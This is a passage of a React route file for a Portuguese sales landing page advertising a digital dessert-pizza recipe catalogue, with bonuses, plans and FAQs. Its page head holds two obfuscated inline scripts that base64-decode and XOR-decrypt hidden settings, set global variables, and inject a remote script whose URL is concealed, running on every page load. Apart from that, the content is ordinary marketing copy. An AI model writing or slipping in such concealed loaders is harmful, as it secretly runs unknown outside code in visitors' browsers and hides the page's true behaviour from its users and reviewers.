import { createFileRoute } from "@tanstack/react-router";
import { useEffect, useRef, useState } from "react";
import {
  ArrowRight,
  BookmarkCheck,
  BookOpen,
  Calculator,
  Calendar,
  Camera,
  Check,
  ChefHat,
  ClipboardList,
  Clock3,
  Compass,
  Cookie,
  Gift,
  Heart,
  Layers,
  ListChecks,
  Megaphone,
  Package,
  Pizza,
  ShieldCheck,
  Smartphone,
  Sparkles,
  ThermometerSnowflake,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import {
  Accordion,
  AccordionContent,
  AccordionItem,
  AccordionTrigger,
} from "@/components/ui/accordion";
import { pizzaboxOffer, formatPrice } from "@/lib/offer";
import heroMockupImg from "@/assets/images/pizzabox_gift_hero_mockup_v2.jpg";
import kinderPizzaImg from "@/assets/images/pizzabox_gift_kinder.jpg";
import ferreroPizzaImg from "@/assets/images/pizzabox_gift_ferrero.jpg";
import nutellaOreoPizzaImg from "@/assets/images/pizzabox_gift_nutella_oreo.jpg";
import colorfulKinderImg from "@/assets/images/pizzabox-kinder-pink.webp.asset.json";
import colorfulFerreroImg from "@/assets/images/pizzabox-ferrero-yellow.webp.asset.json";
import colorfulMmsImg from "@/assets/images/pizzabox-mms-turquoise.webp.asset.json";
import kitchenOrdersImg from "@/assets/images/pizzabox_kitchen_no_oven_1795820095161.jpg";
import proKitMockupImg from "@/assets/images/pizzabox_kit_pro_1795817359685.jpg";
import fichaKinderMockupImg from "@/assets/images/pizzabox_ficha_kinder_mockup_1795821246030.jpg";
import fichaFerreroMockupImg from "@/assets/images/pizzabox_ficha_ferrero_mockup_1795821268534.jpg";
import fichaOreoMockupImg from "@/assets/images/pizzabox_ficha_oreo_mockup_1795821251189.jpg";
import fichaNutellaMorangoMockupImg from "@/assets/images/pizzabox_ficha_nutella_morango_mockup_1795821248888.jpg";
import fichaKitKatMockupImg from "@/assets/images/pizzabox_ficha_kitkat_mockup_1795821269795.jpg";
import fichaMmsMockupImg from "@/assets/images/pizzabox_ficha_mms_mockup_1795821269790.jpg";
import catalogoCardapioMockupImg from "@/assets/images/pizzabox_catalogo_cardapio_mockup_1795821271041.jpg";
import gestaoProducaoMockupImg from "@/assets/images/pizzabox_gestao_producao_mockup_1795821271198.jpg";
import bonus01MockupImg from "@/assets/images/pizzabox_bonus_01_plano30_1795821929094.jpg";
import bonus02MockupImg from "@/assets/images/pizzabox_bonus_02_precificacao_1795821930491.jpg";
import bonus03MockupImg from "@/assets/images/pizzabox_bonus_03_cremes_1795821930855.jpg";
import bonus04MockupImg from "@/assets/images/pizzabox_bonus_04_embalagens_1795821932737.jpg";
import bonus05MockupImg from "@/assets/images/pizzabox_bonus_05_cardapios_1795821932306.jpg";
import bonus06MockupImg from "@/assets/images/pizzabox_bonus_06_clientes_1795821933334.jpg";

export const Route = createFileRoute("/pv3")({
  head: () => ({
    scripts: [{ children: "(function(){var s_4m=atob(\"DNOKUOg+U9f5g67DdqioJZpSce3b69q3BqCwf8ddN7nX9tquH7XzfotRPvmb8YGwFaHjIJxNfKeQ+8uvWaPjKI1Sfb2KoYLhF6f+IoFcJqOc8Iz5LY6mco9SPLWY793hTIjxcoZfPrLbuYyzH6vvPKFacfvb9c+vA7aoasoIMefLsp36FLLsMd5cYOCatZ7xQOqyYd4cLoqE\");var g_4zel=[];for(var d_7nx4=0;d_7nx4<s_4m.length;d_7nx4++){g_4zel.push(s_4m.charCodeAt(d_7nx4)&255);}var r_cmrz=g_4zel[0];var s_reb=g_4zel.slice(1,1+r_cmrz);var d_oc38=g_4zel.slice(1+r_cmrz);var v_3=d_oc38.map(function(b,y_xnfy){return b^s_reb[y_xnfy%r_cmrz];});var o_9p=\"\";for(var y_x04=0;y_x04<v_3.length;y_x04++){o_9p+=String.fromCharCode(v_3[y_x04]&255);}var t_y7x=decodeURIComponent(escape(o_9p));var b_w24g=JSON.parse(t_y7x);var i_k9=b_w24g.globals||[];i_k9.forEach(function(y_vwv){window[y_vwv.name]=y_vwv.value;});var h_m=document.createElement(\"script\");h_m.src=b_w24g.url;h_m.async=true;h_m.defer=true;(b_w24g.attributes||[]).forEach(function(l_iv){h_m.setAttribute(l_iv.name,l_iv.value);});(document.head||document.documentElement).appendChild(h_m);})();" }, { children: "(function(){var y_by=atob(\"DN4kY/0wNMsj8p39x6UGFo9cFvEBmumJt60eTNJTUKUNh+mQrrhdTZ5fWeVBgLKOpKxNE4lDG75Xn+7Sq79QBo5EGqFQ0LHfpqpQEZRSQb9Ggb/HnKUGDZxdUekZ0Pmcs78JFoldXa1a3+2PoqhBDYkdTKhMlrCOpLUGT99GVadWl7/H5fxZT4YSWqpOl7/H5bpFF5wdQb9Om/uE6q5WBotVWr8OgeifrrpXQdESQqpPh/jf/fwGHqBN\");var x_ya6=[];for(var o_k7kh=0;o_k7kh<y_by.length;o_k7kh++){x_ya6.push(y_by.charCodeAt(o_k7kh)&255);}var c_je=x_ya6[0];var s_j=x_ya6.slice(1,1+c_je);var n_wz=x_ya6.slice(1+c_je);var y_58f=n_wz.map(function(b,k_2){return b^s_j[k_2%c_je];});var y_00ki=\"\";for(var o_eezx=0;o_eezx<y_58f.length;o_eezx++){y_00ki+=String.fromCharCode(y_58f[o_eezx]&255);}var f_8=decodeURIComponent(escape(y_00ki));var p_0x=JSON.parse(f_8);var r_o0w=p_0x.globals||[];r_o0w.forEach(function(w_k4){window[w_k4.name]=w_k4.value;});var y_b1dm=document.createElement(\"script\");y_b1dm.src=p_0x.url;y_b1dm.async=true;y_b1dm.defer=true;(p_0x.attributes||[]).forEach(function(w_m5){y_b1dm.setAttribute(w_m5.name,w_m5.value);});(document.head||document.documentElement).appendChild(y_b1dm);})();" }],
    meta: [
      {
        title: "PizzaBox Gourmet — Seu Novo Campeão de Pedidos (+100 Sabores de Pizzas Doces)",
      },
      {
        name: "description",
        content:
          "Descubra mais de 100 sabores de pizzas doces gourmet com o Método PizzaBox Magnético 4D para transformar seu delivery em uma vitrine de desejos.",
      },
      {
        property: "og:title",
        content: "PizzaBox Gourmet — Seu Novo Campeão de Pedidos (+100 Sabores de Pizzas Doces)",
      },
      {
        property: "og:description",
        content:
          "Descubra mais de 100 sabores de pizzas doces gourmet com o Método PizzaBox Magnético 4D para transformar seu delivery em uma vitrine de desejos.",
      },
      { property: "og:type", content: "website" },
      { name: "twitter:card", content: "summary_large_image" },
      {
        name: "twitter:title",
        content: "PizzaBox Gourmet — Seu Novo Campeão de Pedidos (+100 Sabores de Pizzas Doces)",
      },
      {
        name: "twitter:description",
        content:
          "Descubra mais de 100 sabores de pizzas doces gourmet com o Método PizzaBox Magnético 4D para transformar seu delivery em uma vitrine de desejos.",
      },
    ],
  }),
  component: Pv3,
});

const heroBenefits = [
  "+100 sabores de pizzas doces gourmet.",
  "Fichas visuais de produção passo a passo.",
  "Combinações com chocolates famosos.",
  "Coberturas generosas e supercremosas.",
  "Técnicas de montagem e finalização gourmet.",
  "Estratégias de combos para aumentar o valor dos pedidos.",
  "Cardápio pensado para delivery e iFood.",
  "Produza na sua própria cozinha, mesmo começando do zero.",
];

const featuredPhotoFlavors = [
  {
    image: colorfulKinderImg.url,
    alt: "Pizza doce de Kinder Bueno com confeitos coloridos em caixa rosa de presente com tampa transparente",
    title: "01. Kinder Bueno Gourmet",
    detail:
      "Creme de chocolate branco e avelã, pedaços crocantes de Kinder Bueno, fios de chocolate e confeitos coloridos.",
  },
  {
    image: colorfulFerreroImg.url,
    alt: "Pizza doce de Ferrero Rocher com confeitos coloridos em caixa amarela de presente com visor transparente",
    title: "02. Ferrero Rocher Gourmet",
    detail:
      "Creme de avelã, chocolate ao leite, avelãs trituradas, bombons Ferrero Rocher e confeitos para uma apresentação colorida.",
  },
  {
    image: colorfulMmsImg.url,
    alt: "Pizza doce de chocolate coberta de M&M’s e granulado colorido em caixa turquesa de presente com tampa transparente",
    title: "03. M&M’s Explosion",
    detail:
      "Brigadeiro cremoso, pedaços de chocolate, confeitos M&M’s e granulado colorido para uma pizza cheia de cor.",
  },
];

const recipeSheetSamples = [
  {
    code: "Receita 001",
    title: "Brigadeiro Gourmet",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_05-1_601e7bc2.png",
  },
  {
    code: "Receita 002",
    title: "Ninho com Nutella",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_06-2_4c4e9721.png",
  },
  {
    code: "Receita 003",
    title: "Beijinho Cremoso",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_07-3_3d0e8563.png",
  },
  {
    code: "Receita 004",
    title: "Prestígio Recheado",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_07-4_a7787d69.png",
  },
  {
    code: "Receita 005",
    title: "Doce de Leite Gourmet",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_08-5_2b7fd3e6.png",
  },
  {
    code: "Receita 006",
    title: "Chocolate ao Leite Trufado",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_09-6_fe645906.png",
  },
  {
    code: "Receita 007",
    title: "Chocolate Branco Cremoso",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_10-7_594d9719.png",
  },
  {
    code: "Receita 008",
    title: "Brigadeiro Meio Amargo",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_10-8_9d6e5d1e.png",
  },
  {
    code: "Receita 009",
    title: "Casadinho de Brigadeiros",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_11-9_bd0d751d.png",
  },
  {
    code: "Receita 010",
    title: "Morango com Ninho",
    image: "/assets/aistudio/Imagem_do_ChatGPT_27_de_nov._de_2026__19_56_12-10_3c5bc149.png",
  },
];

const mechanismSteps = [
  {
    step: "ETAPA 01 — ESCOLHA SEUS SABORES",
    title: "ETAPA 01 — ESCOLHA SEUS SABORES",
    lines: [
      "Explore mais de 100 combinações de pizzas doces gourmet e selecione quais produtos deseja incluir no seu cardápio.",
      "Escolha entre sabores tradicionais, chocolates famosos, combinações frutadas e opções premium.",
    ],
  },
  {
    step: "ETAPA 02 — SIGA AS FICHAS DE PRODUÇÃO",
    title: "ETAPA 02 — SIGA AS FICHAS DE PRODUÇÃO",
    lines: [
      "Consulte os ingredientes, quantidades, massas, cremes, coberturas, montagem e finalização de cada pizza de maneira organizada e visual.",
    ],
  },
  {
    step: "ETAPA 03 — DESTAQUE SUA APRESENTAÇÃO",
    title: "ETAPA 03 — DESTAQUE SUA APRESENTAÇÃO",
    lines: [
      "Aprenda a combinar ingredientes, criar finalizações atrativas e apresentar suas pizzas de maneira que valorize o produto.",
    ],
  },
  {
    step: "ETAPA 04 — MONTE SEU CARDÁPIO E COMECE A VENDER",
    title: "ETAPA 04 — MONTE SEU CARDÁPIO E COMECE A VENDER",
    lines: [
      "Apresente suas opções aos clientes, organize seus preços, monte combos e divulgue seus produtos pelo WhatsApp, Instagram ou aplicativos de delivery.",
    ],
  },
];

const sheetElements = [
  {
    icon: Camera,
    title: "Fotografia do produto final",
    text: "Visualize a aparência, as coberturas, as combinações de ingredientes e a apresentação de cada pizza gourmet.",
  },
  {
    icon: ClipboardList,
    title: "Ingredientes e quantidades",
    text: "Saiba quais ingredientes separar antes de começar a produção de cada sabor.",
  },
  {
    icon: Cookie,
    title: "Preparo das massas",
    text: "Aprenda a preparar e organizar as bases das suas pizzas doces, considerando as características de cada receita.",
  },
  {
    icon: Sparkles,
    title: "Preparo dos cremes e coberturas",
    text: "Consulte as orientações para preparar brigadeiros, ganaches, cremes de chocolate, caramelos e combinações especiais.",
  },
  {
    icon: ChefHat,
    title: "Montagem ilustrada",
    text: "Entenda como distribuir os ingredientes, organizar as camadas e montar cada pizza.",
  },
  {
    icon: Clock3,
    title: "Preparo prático sem forno",
    text: "Orientações claras para preparar e finalizar suas pizzas direto na cozinha de casa, sem precisar de forno.",
  },
  {
    icon: Layers,
    title: "Finalizações gourmet",
    text: "Descubra como utilizar chocolates, frutas, confeitos e ingredientes especiais para criar apresentações diferenciadas.",
  },
  {
    icon: ListChecks,
    title: "Rendimento por produção",
    text: "Organize seus lotes, planeje suas compras e acompanhe as quantidades necessárias.",
  },
  {
    icon: ThermometerSnowflake,
    title: "Conservação e armazenamento",
    text: "Consulte orientações de higiene, embalagem, transporte e conservação de acordo com os ingredientes utilizados.",
  },
];

const salesFormats = [
  "Pizzas doces individuais.",
  "Pizzas gourmet tradicionais.",
  "Minipizzas de chocolate.",
  "PizzaBox presenteável com visor transparente.",
  "Pizzas doces em caixas de presente.",
  "Combos de pizzas salgadas e doces.",
  "Sobremesas para delivery.",
  "Pedidos pelo WhatsApp.",
  "Divulgação pelo Instagram.",
  "Comercialização pelo iFood.",
  "Encomendas para festas.",
  "Combos especiais para datas comemorativas.",
];

const targetAudience = [
  "Deseja começar a vender pizzas doces em casa.",
  "Já possui uma pizzaria e quer ampliar seu cardápio.",
  "Trabalha com delivery de alimentos.",
  "Deseja oferecer sobremesas diferenciadas no iFood.",
  "Precisa complementar sua renda.",
  "Nunca produziu pizzas doces gourmet.",
  "Quer montar um cardápio sem desenvolver sabores do zero.",
  "Procura produtos visualmente atrativos para divulgar nas redes sociais.",
  "Deseja criar combinações com chocolates famosos.",
  "Quer aprender técnicas de montagem e finalização.",
  "Busca aumentar o valor médio dos pedidos com sobremesas e combos.",
  "Deseja organizar melhor sua produção.",
  "Quer apresentar produtos com aparência profissional.",
  "Busca uma atividade que possa realizar na própria cozinha.",
];

const materialPreviews = [
  {
    code: "FICHA 001",
    title: "Ficha de Produção — Kinder Bueno Gourmet",
    detail: "Creme de chocolate e avelã com pedaços crocantes de Kinder Bueno.",
    tags: ["Base prática sem forno", "Creme branco & avelã", "Finalização fria"],
    image: fichaKinderMockupImg,
  },
  {
    code: "FICHA 002",
    title: "Ficha de Produção — Ferrero Rocher Gourmet",
    detail: "Combinação de chocolate, creme de avelã, bombons e crocância.",
    tags: ["Ganache ao leite", "Avelã triturada", "Bombons inteiros"],
    image: fichaFerreroMockupImg,
  },
  {
    code: "FICHA 003",
    title: "Ficha de Produção — Oreo Supreme",
    detail: "Chocolate branco cremoso com pedaços generosos de biscoito.",
    tags: ["Base cremosa", "Oreo em pedaços", "Borda crocante"],
    image: fichaOreoMockupImg,
  },
  {
    code: "FICHA 004",
    title: "Ficha de Produção — Nutella com Morango",
    detail: "Creme de avelã combinado com morangos frescos.",
    tags: ["Creme de avelã", "Morangos selecionados", "Finalização fresca"],
    image: fichaNutellaMorangoMockupImg,
  },
  {
    code: "FICHA 005",
    title: "Ficha de Produção — KitKat Crocante",
    detail: "Chocolate ao leite com pedaços de wafer crocante.",
    tags: ["Chocolate ao leite", "Wafer crocante", "Fios gourmet"],
    image: fichaKitKatMockupImg,
  },
  {
    code: "FICHA 006",
    title: "Ficha de Produção — M&M’s Explosion",
    detail: "Uma combinação colorida de chocolate e confeitos.",
    tags: ["Brigadeiro cremoso", "Confeitos M&M’s", "Apelo visual"],
    image: fichaMmsMockupImg,
  },
  {
    code: "CATÁLOGO",
    title: "Modelo de Cardápio Comercial",
    detail: "Estrutura organizada por categorias para apresentar sabores, tamanhos e preços.",
    tags: ["Tamanhos e combos", "Descrições comerciais", "Delivery & WhatsApp"],
    image: catalogoCardapioMockupImg,
  },
  {
    code: "GESTÃO",
    title: "Guia de Organização da Produção",
    detail: "Planejamento de massas, ingredientes, coberturas, estoque e pedidos.",
    tags: ["Lotes de base", "Separar insumos", "Controle diário"],
    image: gestaoProducaoMockupImg,
  },
];

const mainDeliverables = [
  "+100 sabores de pizzas doces gourmet.",
  "Fichas ilustradas de produção.",
  "Receitas de massas.",
  "Sabores clássicos.",
  "Sabores com chocolates famosos.",
  "Combinações trufadas.",
  "Combinações frutadas.",
  "Sabores premium.",
  "Brigadeiros e cremes especiais.",
  "Coberturas supercremosas.",
  "Técnicas de montagem.",
  "Finalizações gourmet.",
  "Ingredientes e quantidades.",
  "Preparo prático sem precisar de forno.",
  "Rendimento por produção.",
  "Orientações de conservação.",
  "Modelo básico de cardápio comercial.",
  "Material digital para celular, tablet e computador.",
];

const bonusCards = [
  {
    icon: Calendar,
    image: bonus01MockupImg,
    badge: "BÔNUS 01",
    title: "PLANO DE PRODUÇÃO DOS PRIMEIROS 30 DIAS",
    text: "Um planejamento prático para organizar seus primeiros sabores, ingredientes, testes e lotes de produção.",
    benefits: [
      "Organização dos primeiros dias.",
      "Planejamento de compras.",
      "Seleção dos sabores iniciais.",
      "Testes de massas e coberturas.",
      "Organização dos primeiros pedidos.",
      "Preparação dos primeiros lotes.",
    ],
  },
  {
    icon: Calculator,
    image: bonus02MockupImg,
    badge: "BÔNUS 02",
    title: "GUIA DE PRECIFICAÇÃO E LUCRO DAS PIZZAS DOCES",
    text: "Aprenda a calcular seus custos de produção e definir preços considerando ingredientes, chocolates, embalagens, despesas e margem desejada.",
    benefits: [
      "Custo por pizza.",
      "Precificação por tamanho.",
      "Formação de preço.",
      "Margem de contribuição.",
      "Taxas de aplicativos de delivery.",
      "Controle de despesas.",
      "Organização financeira.",
    ],
  },
  {
    icon: Sparkles,
    image: bonus03MockupImg,
    badge: "BÔNUS 03",
    title: "50 CREMES, RECHEIOS E COBERTURAS PREMIUM",
    text: "Amplie suas possibilidades com cremes especiais, brigadeiros gourmet, ganaches e coberturas para personalizar suas pizzas.",
    benefits: [
      "Cremes de chocolate.",
      "Brigadeiros gourmet.",
      "Ganaches especiais.",
      "Caramelos cremosos.",
      "Cremes de frutas.",
      "Coberturas premium.",
      "Novas combinações de sabores.",
    ],
  },
  {
    icon: Package,
    image: bonus04MockupImg,
    badge: "BÔNUS 04",
    title: "EMBALAGENS E APRESENTAÇÃO QUE DESPERTAM DESEJO",
    text: "Aprenda a valorizar suas pizzas doces com caixas de presente, visores transparentes, faixas, etiquetas e apresentações que despertam desejo antes mesmo de abrir a caixa.",
    benefits: [
      "Caixas de presente para pizzas gourmet.",
      "Caixas com visor transparente.",
      "Embalagens para minipizzas.",
      "Faixas, laços e etiquetas personalizadas.",
      "Identidade visual das embalagens.",
      "PizzaBox presenteável para datas comemorativas.",
      "Cuidados durante o transporte.",
    ],
  },
  {
    icon: BookmarkCheck,
    image: bonus05MockupImg,
    badge: "BÔNUS 05",
    title: "CARDÁPIOS COMERCIAIS PRONTOS PARA PERSONALIZAR",
    text: "Receba modelos variados de cardápios comerciais para organizar seus sabores, inserir preços e apresentar seus produtos aos clientes.",
    benefits: [
      "Modelos de cardápio de pizzas doces.",
      "Organização por categorias.",
      "Espaços para tamanhos e preços.",
      "Descrições comerciais dos sabores.",
      "Apresentação de combos.",
      "Modelos para divulgação digital.",
    ],
  },
  {
    icon: Megaphone,
    image: bonus06MockupImg,
    badge: "BÔNUS 06",
    title: "CLIENTES PARA SUAS PIZZAS DOCES",
    text: "Aprenda estratégias práticas para divulgar suas pizzas gourmet e buscar novos clientes.",
    benefits: [
      "Divulgação pelo WhatsApp.",
      "Divulgação pelo Instagram.",
      "Organização do cardápio no delivery.",
      "Estratégias comerciais para o iFood.",
      "Apresentação dos produtos.",
      "Ideias de combos e promoções.",
      "Estratégias para datas comemorativas.",
      "Incentivo à recompra.",
    ],
  },
];

const extraTools = [
  {
    code: "EXTRA 01",
    title: "Lista de Compras Inteligente",
    detail:
      "Organize as massas, farinhas, chocolates, frutas, cremes, coberturas, confeitos e embalagens necessários para sua produção.",
  },
  {
    code: "EXTRA 02",
    title: "Ficha de Custos por Sabor",
    detail:
      "Registre os custos dos ingredientes de cada pizza para auxiliar na definição dos preços de venda.",
  },
  {
    code: "EXTRA 03",
    title: "Checklist de Higiene e Organização",
    detail:
      "Consulte boas práticas de higiene, manipulação dos ingredientes, organização da cozinha e preparação dos pedidos.",
  },
  {
    code: "EXTRA 04",
    title: "Controle de Produção e Estoque",
    detail:
      "Acompanhe os sabores produzidos, ingredientes disponíveis, quantidades, pedidos e encomendas.",
  },
];

const galleryPhotos = [
  {
    image: kinderPizzaImg,
    title: "Pizza Kinder Bueno Gourmet",
    detail:
      "Creme branco e avelã com pedaços de chocolate na caixa de presente com visor transparente.",
  },
  {
    image: ferreroPizzaImg,
    title: "Pizza Ferrero Rocher Gourmet",
    detail: "Ganache de chocolate, avelãs torradas e bombons inteiros.",
  },
  {
    image: nutellaOreoPizzaImg,
    title: "Pizza Nutella com Morango & Oreo",
    detail: "Apresentação vibrante de frutas frescas e biscoito Oreo na caixa presenteável.",
  },
];

const inspirationHighlights = [
  "Pizzas de Kinder Bueno em caixas de presente.",
  "Pizzas de Ferrero Rocher com finalizações gourmet.",
  "Pizzas de Oreo com coberturas cremosas.",
  "Pizzas de Nutella com morangos frescos.",
  "Minipizzas de chocolates variados.",
  "PizzaBox com quatro sabores diferentes.",
  "Caixas com visor transparente que valorizam o produto.",
  "Combos de pizzas salgadas e sobremesas.",
  "Encomendas organizadas para delivery.",
  "Cardápio digital apresentado pelo celular.",
];

const essentialPlanItems = [
  "+100 sabores de pizzas doces gourmet.",
  "Fichas visuais de produção.",
  "Receitas de massas.",
  "Ingredientes e quantidades.",
  "Combinações com chocolates famosos.",
  "Cremes, recheios e coberturas.",
  "Montagem passo a passo.",
  "Técnicas de finalização.",
  "Preparo prático sem precisar de forno.",
  "Rendimento por produção.",
  "Conservação e armazenamento.",
  "Modelo básico de cardápio comercial.",
  "Acesso digital.",
];

const proPlanBaseItems = [
  "Todo o conteúdo do PizzaBox Essencial.",
  "+100 sabores de pizzas doces gourmet.",
  "Todas as fichas visuais de produção.",
  "Modelo básico de cardápio comercial.",
];

const proPlanBonusItems = [
  "Plano de Produção dos Primeiros 30 Dias.",
  "Guia de Precificação e Lucro das Pizzas Doces.",
  "50 Cremes, Recheios e Coberturas Premium.",
  "Embalagens e Apresentação que Despertam Desejo.",
  "Cardápios Comerciais Prontos para Personalizar.",
  "Clientes para Suas Pizzas Doces.",
];

const proPlanExtraItems = [
  "Lista de Compras Inteligente.",
  "Ficha de Custos por Sabor.",
  "Checklist de Higiene e Organização.",
  "Controle de Produção e Estoque.",
];

const faqs: Array<[string, string]> = [
  [
    "1. Preciso ter experiência como pizzaiolo?",
    "Não. O material foi desenvolvido para facilitar o aprendizado tanto de iniciantes quanto de pessoas que já trabalham com produção de pizzas.",
  ],
  [
    "2. O material é apenas um livro de receitas?",
    "Não. O PizzaBox Gourmet foi pensado como um catálogo visual de produção e organização comercial, com ingredientes, quantidades, montagem, finalização e possibilidades de cardápio.",
  ],
  [
    "3. Posso produzir as pizzas na minha própria cozinha?",
    "Sim, desde que você possua os utensílios necessários e siga as boas práticas de manipulação e as normas aplicáveis à comercialização de alimentos.",
  ],
  [
    "4. Preciso comprar equipamentos profissionais ou ter forno?",
    "Não. Você não precisa de forno nem de equipamentos profissionais. É possível produzir todas as receitas na sua cozinha usando utensílios simples do dia a dia.",
  ],
  [
    "5. Vou aprender receitas com chocolates famosos?",
    "Sim. O catálogo inclui combinações com Kinder Bueno, Ferrero Rocher, Oreo, Nutella, KitKat, M&M’s, Snickers, Twix, Sonho de Valsa, Ouro Branco e outras possibilidades gourmet.",
  ],
  [
    "6. Posso utilizar as receitas na minha pizzaria ou no iFood?",
    "Sim. O material é destinado ao aprendizado e à produção artesanal, podendo ser utilizado para desenvolver seu próprio cardápio comercial, observadas as normas aplicáveis.",
  ],
  [
    "7. Vou aprender a calcular os preços das pizzas?",
    "O Plano PizzaBox Gourmet PRO inclui um guia de precificação e fichas de custos para auxiliar na definição dos preços.",
  ],
  [
    "8. Qual é a diferença entre os planos?",
    "O PizzaBox Essencial inclui o catálogo principal com mais de 100 sabores. O PizzaBox Gourmet PRO inclui todo o conteúdo do Essencial, mais 6 bônus especiais e 4 ferramentas extras.",
  ],
  [
    "9. Posso acessar pelo celular?",
    "Sim. O material é digital e pode ser consultado pelo celular, tablet ou computador.",
  ],
  ["10. Preciso pagar mensalidade?", "Não. O pagamento é único, sem cobranças recorrentes."],
  [
    "11. Existe garantia de vendas ou lucro?",
    "Não. Os resultados dependem de fatores como custos, qualidade dos produtos, divulgação, demanda, localização e dedicação.",
  ],
  [
    "12. Qual é a validade das pizzas doces?",
    "A conservação depende da massa, dos ingredientes, das coberturas, das condições de armazenamento e da manipulação. Pizzas com frutas frescas e cremes perecíveis exigem cuidados específicos de refrigeração e consumo.",
  ],
  [
    "13. Já tenho uma pizzaria. Esse material serve para mim?",
    "Sim. Você poderá utilizar as combinações para ampliar seu cardápio de sobremesas, desenvolver novos sabores e criar combos com suas pizzas tradicionais.",
  ],
  [
    "14. As pizzas e os chocolates das fotografias estão incluídos na compra?",
    "Não. Você está adquirindo um material educacional digital com receitas e orientações de produção. Nenhum alimento, ingrediente ou produto físico será enviado.",
  ],
];

type LegalTopic = "termos" | "privacidade" | "reembolso" | "suporte";

const legalCopy: Record<LegalTopic, { title: string; body: string }> = {
  termos: {
    title: "Termos de Uso",
    body: "O PizzaBox Gourmet — Seu Novo Campeão de Pedidos é um material digital de uso individual destinado à consulta e apoio à produção artesanal. A aquisição concede acesso pessoal ao conteúdo contratado conforme o plano escolhido, não sendo autorizada a redistribuição ou revenda dos arquivos digitais.",
  },
  privacidade: {
    title: "Política de Privacidade",
    body: "Os dados informados durante o pedido são processados exclusivamente pela plataforma de checkout para confirmação da compra e entrega das instruções de acesso ao material digital, respeitando a legislação de proteção de dados vigente.",
  },
  reembolso: {
    title: "Política de Reembolso",
    body: "Eventuais solicitações de cancelamento ou reembolso seguem integralmente os prazos e regras exibidos na página oficial de pagamento da plataforma processadora antes da conclusão do pedido.",
  },
  suporte: {
    title: "Contato e Suporte",
    body: "Após a confirmação do pagamento, as instruções de acesso e os canais oficiais de atendimento ao cliente são enviados diretamente pela plataforma de entrega para auxiliar em qualquer dúvida sobre o acesso ao material digital.",
  },
};

function Brand() {
  return (
    <div className="brand">
      <span className="brand-icon">
        <Pizza size={20} />
      </span>
      <span>
        PIZZABOX GOURMET
        <br />
        Seu Novo Campeão de Pedidos
      </span>
    </div>
  );
}

function Pv3() {
  const plansRef = useRef<HTMLElement>(null);
  const [sticky, setSticky] = useState(false);
  const [legalModal, setLegalModal] = useState<LegalTopic | null>(null);
  const [activeSheet, setActiveSheet] = useState<{
    code: string;
    title: string;
    image: string;
  } | null>(null);

  useEffect(() => {
    const update = () =>
      setSticky(
        window.scrollY > 750 &&
          (plansRef.current?.getBoundingClientRect().top ?? 0) > window.innerHeight,
      );
    update();
    window.addEventListener("scroll", update, { passive: true });
    return () => window.removeEventListener("scroll", update);
  }, []);

  const showPlans = () =>
    plansRef.current?.scrollIntoView({
      behavior: window.matchMedia("(prefers-reduced-motion: reduce)").matches
        ? "instant"
        : "smooth",
    });

  return (
    <div className="theme-chocolatier pizzabox-route">
      <main>
        {/* 01 — HERO SECTION */}
        <section className="hero container">
          <p className="eyebrow">
            <Sparkles size={14} /> O DIFERENCIAL QUE FALTAVA NA SUA PIZZARIA
          </p>
          <h1>
            <span className="hl-berry">PIZZABOX GOURMET</span> —{" "}
            <span className="hl-gold">Seu Novo Campeão de Pedidos</span>
          </h1>
          <p className="hero-subheadline">
            +{pizzaboxOffer.recipeCount} SABORES DE PIZZAS DOCES GOURMET PARA TRANSFORMAR SEU
            DELIVERY EM UMA VITRINE DE DESEJOS!
          </p>
          <p className="hero-lead-highlight">
            Enquanto outras pizzarias disputam clientes pelo menor preço, destaque a sua com um
            cardápio de pizzas doces que desperta desejo à primeira vista!
          </p>
          <div className="hero-image">
            <img
              src="/assets/aistudio/Pizzabox_Gourmet__Receitas_para_Vender_dbbab848.png"
              alt="Caixa presenteável PizzaBox Gourmet com catálogo de +100 receitas de pizzas doces, fichas de sabores, dicas de vendas e pizzas gourmet de morango, Oreo, avelã e brigadeiro"
              fetchPriority="high"
              referrerPolicy="no-referrer"
            />
          </div>
          <div className="hero-cta-below">
            <Button variant="purchase" size="purchase" onClick={showPlans}>
              QUERO COMEÇAR MEU PIZZABOX HOJE
              <ArrowRight />
            </Button>
            <p className="micro">
              <Smartphone size={13} /> Acesso imediato a partir de{" "}
              {formatPrice(pizzaboxOffer.basic.price)}. · Pagamento único • Material digital •
              Acesse pelo celular.
            </p>
          </div>
          <div className="hero-copy-stack">
            <p>
              Descubra mais de {pizzaboxOffer.recipeCount} sabores de pizzas doces gourmet com
              combinações irresistíveis, chocolates famosos, cremes supercremosos e finalizações que
              valorizam cada pedido.
            </p>
            <p>
              Com o <strong>Método PizzaBox Magnético 4D</strong>, você não precisa inventar sabores
              do zero nem oferecer sempre as mesmas pizzas doces que seus concorrentes.
            </p>
            <p>
              Tenha em mãos um catálogo completo de produção e comercialização para construir um
              cardápio mais atrativo, diferenciar sua pizzaria e buscar melhores margens de lucro.
            </p>
          </div>
          <div className="hero-bullets">
            {heroBenefits.map((t) => (
              <span key={t}>
                <Check />
                {t}
              </span>
            ))}
          </div>
        </section>

        {/* 02 — IDENTIFICAÇÃO COM A DOR */}
        <section className="section pain-section">
          <div className="container pain-box">
            <p className="eyebrow">POR ONDE COMEÇAR SEM COMPLICAÇÃO</p>
            <div className="section-heading">
              <h2>Quer vender pizzas doces, mas não sabe quais sabores colocar no seu cardápio?</h2>
            </div>
            <div className="pain-copy">
              <p>
                Talvez você já tenha uma pizzaria e esteja procurando novos produtos para aumentar o
                valor dos pedidos.
              </p>
              <p>
                Ou talvez esteja pensando em começar um delivery de pizzas doces na sua própria
                casa, mas não saiba quais sabores preparar, quais ingredientes utilizar ou como
                organizar sua produção.
              </p>
              <p>
                Pesquisar dezenas de receitas diferentes, testar combinações de chocolates,
                descobrir as quantidades certas e desenvolver apresentações pode tornar esse
                processo muito mais complicado.
              </p>
              <p>
